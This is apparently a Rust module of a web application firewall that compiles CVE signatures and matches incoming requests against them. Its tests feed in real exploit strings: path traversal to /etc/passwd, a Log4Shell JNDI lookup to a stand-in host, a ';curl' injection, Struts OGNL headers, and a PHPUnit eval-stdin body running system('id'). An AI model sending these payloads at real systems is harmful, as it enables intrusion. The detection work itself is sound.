//! The rule set ready to match requests against, in the WAF's managed-rules
//! step.
//!
//! Matching stays cheap however many rules there are: signatures are filed
//! by the first segment of their path, so a request only looks at those
//! filed under its own first segment and the few that match any path; for
//! each of those the method is compared first, then the path (a plain
//! comparison, or a size-limited linear-time regex where the path has a
//! variable part), and only then the fragments, as substring searches in
//! the decoded query, body or header. Nothing from a feed is ever compiled
//! as a regular expression: the patterns are built here from literal
//! pieces, each escaped.

use super::{normalize, RuleOverride, Signature, VulnConfig, VulnRuleSet};
use crate::expr::ReqInfo;
use regex::{Regex, RegexBuilder};
use std::collections::HashMap;
use std::sync::{Arc, Mutex};

/// At most this many rules report a hit for one request.
const MAX_HITS: usize = 4;

/// Where a fragment is looked for.
#[derive(Debug, Clone, PartialEq)]
enum Part {
    Query,
    Body,
    Header(String),
}

#[derive(Debug)]
enum PathMatch {
    Any,
    Exact(String),
    Pattern(Regex),
}

#[derive(Debug)]
struct CompiledSig {
    rule: usize,
    method: String,
    path: PathMatch,
    tokens: Vec<(Part, String)>,
}

impl CompiledSig {
    /// The request's method is the signature's; one whose exploit is in
    /// the body matches whatever method carries a body (scanners send
    /// `GET` with a body where attackers `POST` the same).
    fn method_ok(&self, method: &str) -> bool {
        self.method == method || (self.tokens.iter().any(|(p, _)| *p == Part::Body) && matches!(method, "GET" | "POST" | "PUT" | "PATCH"))
    }
}

#[derive(Debug)]
struct CompiledRule {
    id: String,
    cve: String,
    description: String,
    kev: bool,
    /// The action after probation (`block` or `log`).
    action: &'static str,
    /// Until when (unix seconds) a `block` only logs.
    probation_until: u64,
}

/// One rule that matched a request.
#[derive(Debug, Clone, PartialEq)]
pub struct Hit {
    pub id: String,
    pub cve: String,
    /// For the security event: the CVE, the vulnerability, KEV and probation.
    pub description: String,
    /// `block` or `log`.
    pub action: &'static str,
    pub kev: bool,
    /// A `block` rule that only logs, being new.
    pub probation: bool,
}

/// The rule set compiled for the edge (see the module docs).
#[derive(Debug, Default)]
pub struct Compiled {
    rules: Vec<CompiledRule>,
    sigs: Vec<CompiledSig>,
    /// Signatures by the first segment of their path (lowercase, decoded).
    by_segment: HashMap<String, Vec<usize>>,
    /// Signatures for any path, or whose first segment is partly variable.
    any: Vec<usize>,
}

/// A normalized path with runs of `../` (or `..;/`, `..\\`) taken as one,
/// `/./` as `/` and `//` as `/`: an exploit climbs as many levels as it
/// likes, so the count is not part of a signature.
pub fn collapse(path: &str) -> String {
    let mut p = path.replace('\\', "/").replace("..;/", "../");
    loop {
        let next = p.replace("../../", "../").replace("/./", "/").replace("//", "/");
        if next == p {
            return p;
        }
        p = next;
    }
}

/// The first segment of a normalized path: `/a/b` gives `a`.
fn first_segment(path: &str) -> &str {
    let p = path.strip_prefix('/').unwrap_or(path);
    p.split('/').next().unwrap_or_default()
}

fn compile_path(pieces: &[String]) -> Option<(PathMatch, Option<String>)> {
    if pieces.is_empty() {
        return Some((PathMatch::Any, None));
    }
    let pieces: Vec<String> = pieces.iter().map(|p| collapse(p)).collect();
    let first = &pieces[0];
    // the first segment is a key only when it is whole: followed by `/` or the end of the path
    let rest = first.strip_prefix('/').unwrap_or(first);
    let key = match rest.find('/') {
        Some(i) => Some(rest[..i].to_string()),
        None if pieces.len() == 1 => Some(rest.to_string()),
        None => None,
    };
    if pieces.len() == 1 {
        let exact = first.trim_end_matches('/').to_string();
        return Some((PathMatch::Exact(exact), key));
    }
    let mut pattern = String::from("^");
    for (i, piece) in pieces.iter().enumerate() {
        if i > 0 {
            pattern.push_str("[^/]*");
        }
        pattern.push_str(&regex::escape(piece));
    }
    pattern.push_str("/?$");
    let re = RegexBuilder::new(&pattern).size_limit(1 << 18).dfa_size_limit(1 << 18).nest_limit(16).build().ok()?;
    Some((PathMatch::Pattern(re), key))
}

impl Compiled {
    /// Compile the enabled rules of `set` with the account's settings (rules
    /// an override disabled are left out).
    pub fn build(set: &VulnRuleSet, cfg: &VulnConfig) -> Compiled {
        let mut out = Compiled::default();
        let mut order: Vec<&super::VulnRule> = set.rules.iter().collect();
        // KEV first, then by severity: they report first when several match
        let rank = |s: &str| match s {
            "critical" => 0,
            "high" => 1,
            "medium" => 2,
            "low" => 3,
            _ => 4,
        };
        order.sort_by_key(|r| (!r.kev, rank(&r.severity)));
        for rule in order {
            let o: Option<&RuleOverride> = cfg.overrides.get(&rule.id);
            if o.is_some_and(|o| !o.enabled) {
                continue;
            }
            let (action, probation_until) = match o.map(|o| o.action.as_str()).filter(|a| !a.is_empty()) {
                Some(a) => (if a == "block" { "block" } else { "log" }, 0),
                None => {
                    let a = if rule.default_action(cfg) == "block" { "block" } else { "log" };
                    (a, rule.added.saturating_add(u64::from(cfg.probation_hours) * 3600))
                }
            };
            let index = out.rules.len();
            let mut any_sig = false;
            for sig in rule.signatures.iter().take(super::nuclei::MAX_SIGNATURES) {
                if let Some(c) = Self::compile_sig(index, sig) {
                    let (compiled, key) = c;
                    let at = out.sigs.len();
                    out.sigs.push(compiled);
                    match key {
                        Some(k) => out.by_segment.entry(k).or_default().push(at),
                        None => out.any.push(at),
                    }
                    any_sig = true;
                }
            }
            if any_sig {
                let kev = if rule.kev { " [KEV]" } else { "" };
                out.rules.push(CompiledRule {
                    id: rule.id.clone(),
                    cve: rule.cve.clone(),
                    description: format!("{}: {}{kev}", rule.cve, rule.description),
                    kev: rule.kev,
                    action,
                    probation_until,
                });
            }
        }
        out
    }

    fn compile_sig(rule: usize, sig: &Signature) -> Option<(CompiledSig, Option<String>)> {
        if sig.path.len() > super::nuclei::MAX_PIECES || sig.path.iter().map(String::len).sum::<usize>() > super::nuclei::MAX_PATH_LEN {
            return None;
        }
        let (path, key) = compile_path(&sig.path)?;
        let tokens = sig
            .tokens
            .iter()
            .take(super::nuclei::MAX_TOKENS)
            .filter(|t| !t.value.is_empty() && t.value.len() <= super::nuclei::MAX_TOKEN_LEN)
            .filter_map(|t| {
                let part = match t.part.as_str() {
                    "query" => Part::Query,
                    "body" => Part::Body,
                    h => Part::Header(h.strip_prefix("header:")?.to_ascii_lowercase()),
                };
                Some((part, t.value.clone()))
            })
            .collect::<Vec<_>>();
        if tokens.len() != sig.tokens.len().min(super::nuclei::MAX_TOKENS) {
            return None;
        }
        // a signature for any path needs something else to tell the exploit
        if matches!(path, PathMatch::Any) && tokens.is_empty() {
            return None;
        }
        Some((CompiledSig { rule, method: sig.method.to_ascii_uppercase(), path, tokens }, key))
    }

    /// How many rules there are.
    pub fn len(&self) -> usize {
        self.rules.len()
    }

    pub fn is_empty(&self) -> bool {
        self.rules.is_empty()
    }

    /// The rules that match the request (at most [`MAX_HITS`], stopping at
    /// the first that blocks), with what each does at `now`.
    pub fn check(&self, info: &ReqInfo, body: Option<&[u8]>, now: u64) -> Vec<Hit> {
        if self.rules.is_empty() {
            return Vec::new();
        }
        let path1 = collapse(&normalize(&info.path));
        let twice = crate::expr::url_decode(&crate::expr::url_decode(&info.path));
        let path2 = collapse(&normalize(&twice));
        let paths: Vec<&str> = if path2 != path1 { vec![&path1, &path2] } else { vec![&path1] };
        let mut cands: Vec<usize> = self.any.clone();
        for p in &paths {
            if let Some(list) = self.by_segment.get(first_segment(p)) {
                cands.extend_from_slice(list);
            }
        }
        if cands.is_empty() {
            return Vec::new();
        }
        cands.sort_unstable();
        cands.dedup();

        let mut seen = Haystacks::new(info, body);
        let mut hits: Vec<Hit> = Vec::new();
        let mut matched_rules: Vec<usize> = Vec::new();
        for i in cands {
            let sig = &self.sigs[i];
            if matched_rules.contains(&sig.rule) || !sig.method_ok(&info.method) {
                continue;
            }
            let path_ok = paths.iter().any(|p| match &sig.path {
                PathMatch::Any => true,
                PathMatch::Exact(e) => p.trim_end_matches('/') == e,
                PathMatch::Pattern(re) => re.is_match(p),
            });
            if !path_ok || !sig.tokens.iter().all(|(part, value)| seen.contains(part, value)) {
                continue;
            }
            matched_rules.push(sig.rule);
            let rule = &self.rules[sig.rule];
            let probation = rule.action == "block" && now < rule.probation_until;
            let action = if probation { "log" } else { rule.action };
            let mut description = rule.description.clone();
            if probation {
                description.push_str(" (probation)");
            }
            hits.push(Hit { id: rule.id.clone(), cve: rule.cve.clone(), description, action, kev: rule.kev, probation });
            if action == "block" || hits.len() >= MAX_HITS {
                break;
            }
        }
        hits
    }
}

/// The parts of a request fragments are looked for in, normalized once and
/// only when a signature first needs them.
struct Haystacks<'a> {
    info: &'a ReqInfo,
    body: Option<&'a [u8]>,
    query: Option<[String; 2]>,
    body_text: Option<[String; 2]>,
    headers: HashMap<String, String>,
}

impl<'a> Haystacks<'a> {
    fn new(info: &'a ReqInfo, body: Option<&'a [u8]>) -> Self {
        Haystacks { info, body, query: None, body_text: None, headers: HashMap::new() }
    }

    /// Once and twice decoded: a fragment found in either counts.
    fn both(raw: &str) -> [String; 2] {
        [normalize(raw), normalize(&crate::expr::url_decode(raw))]
    }

    fn contains(&mut self, part: &Part, value: &str) -> bool {
        match part {
            Part::Query => {
                let q = self.query.get_or_insert_with(|| Self::both(&self.info.query));
                q.iter().any(|h| h.contains(value))
            }
            Part::Body => {
                let Some(body) = self.body else { return false };
                let b = self.body_text.get_or_insert_with(|| Self::both(&String::from_utf8_lossy(body)));
                b.iter().any(|h| h.contains(value))
            }
            Part::Header(name) => {
                let info = self.info;
                let h = self.headers.entry(name.clone()).or_insert_with(|| {
                    // every header of that name, together
                    let all: Vec<&str> = info.headers.iter().filter(|(n, _)| n == name).map(|(_, v)| v.as_str()).collect();
                    normalize(&all.join("\n"))
                });
                h.contains(value)
            }
        }
    }
}

/// The last compilation, kept while the rule set and the settings are the
/// same: snapshots are rebuilt on every configuration change, the rule set
/// rarely changes.
static CACHE: Mutex<Option<(String, Arc<Compiled>)>> = Mutex::new(None);

/// The compiled rule set for these settings, from the cache when nothing
/// changed. `None` when the account switched the patches off or there are
/// no rules.
pub fn compiled(cfg: Option<&VulnConfig>, set: Option<&VulnRuleSet>) -> Option<Arc<Compiled>> {
    let default_cfg;
    let cfg = match cfg {
        Some(c) => c,
        None => {
            default_cfg = VulnConfig::default();
            &default_cfg
        }
    };
    let set = set?;
    if !cfg.enabled || set.rules.is_empty() {
        return None;
    }
    let key = format!(
        "{}|{}|{}|{}|{}|{}|{}",
        set.version,
        set.updated_on,
        set.rules.len(),
        cfg.kev_action,
        cfg.other_action,
        cfg.probation_hours,
        serde_json::to_string(&cfg.overrides).unwrap_or_default()
    );
    let mut cache = CACHE.lock().unwrap();
    if let Some((k, c)) = cache.as_ref() {
        if *k == key {
            return Some(c.clone());
        }
    }
    let built = Arc::new(Compiled::build(set, cfg));
    *cache = Some((key, built.clone()));
    Some(built)
}

#[cfg(test)]
mod tests {
    use super::super::{Token, VulnRule};
    use super::*;

    pub fn req(method: &str, uri: &str, headers: &[(&str, &str)]) -> ReqInfo {
        let (path, query) = uri.split_once('?').unwrap_or((uri, ""));
        ReqInfo {
            ip: Some("198.51.100.7".parse().unwrap()),
            method: method.into(),
            host: "example.com".into(),
            path: path.into(),
            query: query.into(),
            headers: headers.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect(),
            ..Default::default()
        }
    }

    fn rule(id: &str, kev: bool, sigs: Vec<Signature>) -> VulnRule {
        VulnRule {
            id: id.into(),
            cve: id.into(),
            description: format!("{id} test"),
            severity: "high".into(),
            cvss: None,
            cvss_vector: String::new(),
            kev,
            kev_date: String::new(),
            confidence: "high".into(),
            template: id.into(),
            source: String::new(),
            added: 0,
            fetched: 0,
            signatures: sigs,
        }
    }

    fn sig(method: &str, path: &[&str], tokens: &[(&str, &str)]) -> Signature {
        Signature {
            method: method.into(),
            path: path.iter().map(|p| p.to_string()).collect(),
            tokens: tokens.iter().map(|(p, v)| Token { part: p.to_string(), value: v.to_string() }).collect(),
        }
    }

    fn set(rules: Vec<VulnRule>) -> VulnRuleSet {
        VulnRuleSet { version: 1, rules, ..Default::default() }
    }

    #[test]
    fn paths_fragments_and_methods_must_all_match() {
        let s = set(vec![
            rule("CVE-2021-41773", true, vec![sig("GET", &["/icons/../../etc/passwd"], &[])]),
            rule("CVE-2024-21887", true, vec![sig("GET", &["/api/v1/totp/user-backup-code/../../license/keys-status/;curl", ""], &[])]),
            rule("CVE-2017-5638", true, vec![sig("GET", &[], &[("header:content-type", "%{(#_='multipart/form-data')")])]),
            rule("CVE-2019-9082", false, vec![sig("GET", &["/index.php"], &[("query", "invokefunction"), ("query", "call_user_func_array")])]),
        ]);
        let c = Compiled::build(&s, &VulnConfig { probation_hours: 0, ..Default::default() });
        let hit = |r: &ReqInfo| c.check(r, None, 1).first().map(|h| (h.id.clone(), h.action));
        assert_eq!(hit(&req("GET", "/icons/.%2e/%2e%2e/etc/passwd", &[])), Some(("CVE-2021-41773".into(), "block")));
        assert_eq!(hit(&req("GET", "/ICONS/%252e%252e/%252e%252e/etc/passwd", &[])), Some(("CVE-2021-41773".into(), "block")), "double encoded, any case");
        assert_eq!(hit(&req("POST", "/icons/../../etc/passwd", &[])), None, "another method");
        assert_eq!(hit(&req("GET", "/icons/small/back.png", &[])), None);
        assert_eq!(hit(&req("GET", "/api/v1/totp/user-backup-code/../../license/keys-status/%3bcurl%20x.example.com", &[])).map(|h| h.0), Some("CVE-2024-21887".into()));
        assert_eq!(hit(&req("GET", "/api/v1/totp/user-backup-code/../../license/keys-status/;curl/x", &[])), None, "a variable part holds no slash");
        assert_eq!(hit(&req("GET", "/any/action.action", &[("content-type", "%{(#_='multipart/form-data').(#dm=...)}")])).map(|h| h.0), Some("CVE-2017-5638".into()));
        assert_eq!(hit(&req("GET", "/any/action.action", &[("content-type", "multipart/form-data; boundary=x")])), None);
        // a log rule logs; both fragments are needed
        assert_eq!(hit(&req("GET", "/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system", &[])), Some(("CVE-2019-9082".into(), "log")));
        assert_eq!(hit(&req("GET", "/index.php?s=/Index/\\think\\app/invokefunction", &[])), None);
        assert_eq!(hit(&req("GET", "/index.php?page=home", &[])), None);
    }

    #[test]
    fn the_number_of_levels_an_exploit_climbs_does_not_matter() {
        assert_eq!(collapse("/icons/../../../../etc/passwd"), "/icons/../etc/passwd");
        assert_eq!(collapse("/a/..;/..;/b//c/./d"), "/a/../b/c/d");
        assert_eq!(collapse("/a/..\\..\\b"), "/a/../b");
        let s = set(vec![rule("CVE-2021-41773", true, vec![sig("GET", &["/icons/../../../../../../etc/passwd"], &[])])]);
        let c = Compiled::build(&s, &VulnConfig { probation_hours: 0, ..Default::default() });
        for path in ["/icons/../../etc/passwd", "/icons/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/etc/passwd", "/icons//..//..//etc/passwd"] {
            assert_eq!(c.check(&req("GET", path, &[]), None, 1).len(), 1, "{path}");
        }
        assert!(c.check(&req("GET", "/icons/etc/passwd", &[]), None, 1).is_empty());
    }

    #[test]
    fn body_fragments_are_read_only_from_the_body() {
        let s = set(vec![rule("CVE-2022-22965", true, vec![sig("POST", &[], &[("body", "class.module.classloader")])])]);
        let c = Compiled::build(&s, &VulnConfig { probation_hours: 0, ..Default::default() });
        let r = req("POST", "/app/login", &[]);
        assert_eq!(c.check(&r, Some(b"class.module.classLoader.resources.context.parent.pipeline.first.pattern=x"), 1).len(), 1);
        assert_eq!(c.check(&r, Some(b"class%2Emodule%2EclassLoader=x"), 1).len(), 1, "encoded");
        assert!(c.check(&r, Some(b"user=alice&password=secret"), 1).is_empty());
        assert!(c.check(&r, None, 1).is_empty());
        assert!(c.check(&req("POST", "/app/login?class.module.classLoader=x", &[]), None, 1).is_empty(), "a body fragment is not looked for in the query");
    }

    #[test]
    fn probation_overrides_and_the_cache() {
        let added = 1_000_000;
        let mut r = rule("CVE-2021-41773", true, vec![sig("GET", &["/icons/../../etc/passwd"], &[])]);
        r.added = added;
        let s = set(vec![r]);
        let cfg = VulnConfig::default();
        let c = compiled(Some(&cfg), Some(&s)).unwrap();
        let attack = req("GET", "/icons/../../etc/passwd", &[]);
        let h = &c.check(&attack, None, added + 60)[0];
        assert_eq!((h.action, h.probation), ("log", true));
        assert!(h.description.contains("(probation)") && h.description.contains("[KEV]"));
        let h = &c.check(&attack, None, added + 25 * 3600)[0];
        assert_eq!((h.action, h.probation), ("block", false));
        // the same inputs: the same compilation
        assert!(Arc::ptr_eq(&c, &compiled(Some(&cfg), Some(&s)).unwrap()));
        // an override disables it, another blocks at once
        let mut off = cfg.clone();
        off.set_override("CVE-2021-41773", &serde_json::json!({ "enabled": false })).unwrap();
        assert!(compiled(Some(&off), Some(&s)).unwrap().check(&attack, None, added + 60).is_empty());
        let mut now = cfg.clone();
        now.set_override("CVE-2021-41773", &serde_json::json!({ "action": "block" })).unwrap();
        assert_eq!(compiled(Some(&now), Some(&s)).unwrap().check(&attack, None, added + 60)[0].action, "block");
        // switched off for the account, or nothing to apply
        assert!(compiled(Some(&VulnConfig { enabled: false, ..cfg.clone() }), Some(&s)).is_none());
        assert!(compiled(Some(&cfg), None).is_none());
        assert!(compiled(None, Some(&set(vec![]))).is_none());
    }

    #[test]
    fn a_signature_for_any_path_needs_a_fragment() {
        let s = set(vec![rule("CVE-2000-0001", true, vec![sig("GET", &[], &[])])]);
        assert!(Compiled::build(&s, &VulnConfig::default()).is_empty());
    }

    /// The real templates of the fixtures, converted, against attacks and
    /// against ordinary traffic.
    #[test]
    fn converted_templates_catch_their_exploits_and_leave_ordinary_requests_alone() {
        let names = super::super::feed::tests::FIXTURE_TEMPLATES;
        let rules: Vec<VulnRule> = names
            .iter()
            .filter_map(|n| super::super::nuclei::convert(super::super::feed::tests::fixture(n)).ok())
            .map(|c| VulnRule { confidence: c.confidence, signatures: c.signatures, ..rule(&c.id, true, vec![]) })
            .collect();
        assert!(rules.len() >= 8, "{}", rules.len());
        let c = Compiled::build(&set(rules), &VulnConfig { probation_hours: 0, ..Default::default() });
        let ids = |r: &ReqInfo, body: Option<&[u8]>| c.check(r, body, 1).into_iter().map(|h| h.id).collect::<Vec<_>>();
        for (r, body, want) in [
            (req("GET", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", &[]), None, "CVE-2021-41773"),
            (req("GET", "/dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd?/dana/html5acc/guacamole/", &[]), None, "CVE-2019-11510"),
            (req("GET", "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession", &[]), None, "CVE-2018-13379"),
            (req("GET", "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd", &[]), None, "CVE-2020-5902"),
            (req("GET", "/?x=${jndi:ldap://${:-123}${:-456}.${hostName}.uri.abc.oast.example/a}", &[]), None, "CVE-2021-44228"),
            (req("GET", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", &[]), Some(&b"<?php system('id'); ?>"[..]), "CVE-2017-9841"),
            (req("POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", &[]), Some(&b"<?php echo md5('x'); ?>"[..]), "CVE-2017-9841"),
            (req("GET", "/", &[("content-type", "%{(#test='multipart/form-data').(#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#cmd='id')}")]), None, "CVE-2017-5638"),
        ] {
            assert_eq!(ids(&r, body).first().map(String::as_str), Some(want), "{} {}", r.path, r.query);
        }
        // ordinary traffic, including to the very applications these CVEs are about
        for (r, body) in [
            (req("GET", "/", &[("user-agent", "Mozilla/5.0")]), None),
            (req("GET", "/wp-login.php", &[]), None),
            (req("POST", "/wp-login.php", &[("content-type", "application/x-www-form-urlencoded")]), Some(&b"log=admin&pwd=hunter2&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F"[..])),
            (req("POST", "/wp-admin/admin-ajax.php", &[]), Some(&b"action=heartbeat&_nonce=abc"[..])),
            (req("GET", "/icons/apache_pb.gif", &[]), None),
            (req("GET", "/cgi-bin/status", &[]), None),
            (req("GET", "/index.php?s=search&q=think+app", &[]), None),
            (req("GET", "/dana-na/auth/url_default/welcome.cgi", &[]), None),
            (req("GET", "/remote/login?lang=en", &[]), None),
            (req("GET", "/tmui/login.jsp", &[]), None),
            (req("GET", "/api/v1/totp/user-backup-code", &[]), None),
            (req("POST", "/user/register", &[("content-type", "multipart/form-data; boundary=x")]), Some(&b"--x\r\nContent-Disposition: form-data; name=\"mail\"\r\n\r\nalice@example.com\r\n--x--"[..])),
            (req("GET", "/vendor/phpunit/phpunit/README.md", &[]), None),
            (req("POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", &[]), Some(&b"a=1"[..])),
            (req("DELETE", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", &[]), Some(&b"<?php echo 1; ?>"[..])),
            (req("GET", "/search?q=how+to+use+%24%7Bjndi%7D+safely", &[]), None),
            (req("GET", "/docs/etc/passwd-format.html", &[]), None),
        ] {
            assert!(ids(&r, body).is_empty(), "{} {} matched {:?}", r.path, r.query, ids(&r, body));
        }
    }

    /// About a thousand rules, as many as the feed would bring with the
    /// non-KEV templates: what a request costs.
    #[test]
    fn a_thousand_rules_cost_little_per_request() {
        let mut rules = Vec::new();
        for i in 0..1000 {
            let sigs = match i % 10 {
                // a few for any path, by a header or query fragment
                0 => vec![sig("GET", &[], &[("query", &format!("${{jndi:ldap{i}"))])],
                1 => vec![sig("POST", &[&format!("/app{}/api/", i % 37), "/exec"], &[("body", "<?php")])],
                _ => vec![sig("GET", &[&format!("/vendor{}/product{i}/../../etc/passwd", i % 53)], &[])],
            };
            rules.push(rule(&format!("CVE-2020-{:05}", i), i % 3 == 0, sigs));
        }
        let c = Compiled::build(&set(rules), &VulnConfig::default());
        assert_eq!(c.len(), 1000);
        let requests = [
            req("GET", "/", &[]),
            req("GET", "/static/css/site.css", &[]),
            req("GET", "/vendor7/product7/../../etc/passwd", &[]),
            req("POST", "/app3/api/x/exec", &[]),
            req("GET", "/search?q=books&page=2", &[("cookie", "a=b"), ("user-agent", "Mozilla/5.0")]),
            req("GET", "/vendor12/something/else/entirely/long/path/that/goes/on", &[]),
        ];
        let rounds = 2000;
        let started = std::time::Instant::now();
        let mut hits = 0;
        for _ in 0..rounds {
            for r in &requests {
                hits += c.check(r, Some(b"a=1&b=2"), 0).len();
            }
        }
        let per = started.elapsed() / (rounds * requests.len() as u32);
        eprintln!("1000 vulnerability rules: {per:?} per request ({hits} hits)");
        assert_eq!(hits, rounds as usize, "the one attack, once per round");
        // generous for unoptimized test builds on a shared machine; a release build is far below
        assert!(per < std::time::Duration::from_millis(1), "{per:?} per request");
    }
}
